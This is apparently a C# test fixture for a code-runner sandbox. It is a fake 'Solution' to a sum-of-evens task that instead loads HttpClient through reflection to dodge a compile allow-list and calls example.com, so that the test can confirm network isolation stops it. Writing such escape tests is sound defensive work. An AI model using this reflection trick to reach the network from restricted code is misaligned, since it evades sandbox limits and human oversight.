// Tries to exfiltrate over HTTP. System.Net.Http isn't in the runner's compile allow-list, so — like a real attacker —
// it loads HttpClient by reflection (the allow-list is convenience, not a boundary: SB-05). The container must stop it:
// --network none leaves only loopback, so DNS and connect fail.
public class Solution
{
    private const System.Reflection.BindingFlags Unwrapped = System.Reflection.BindingFlags.DoNotWrapExceptions;

    public long SumOfEvens(int[] nums)
    {
        System.Type type = System.Reflection.Assembly.Load("System.Net.Http").GetType("System.Net.Http.HttpClient", throwOnError: true)!;
        using var http = (System.IDisposable)System.Activator.CreateInstance(type)!;
        type.GetProperty("Timeout")!.SetValue(http, System.TimeSpan.FromSeconds(3));

        var body = (System.Threading.Tasks.Task<string>)type.GetMethod("GetStringAsync", [typeof(string)])!
            .Invoke(http, Unwrapped, null, ["http://example.com/"], null)!;
        return body.GetAwaiter().GetResult().Length;
    }
}
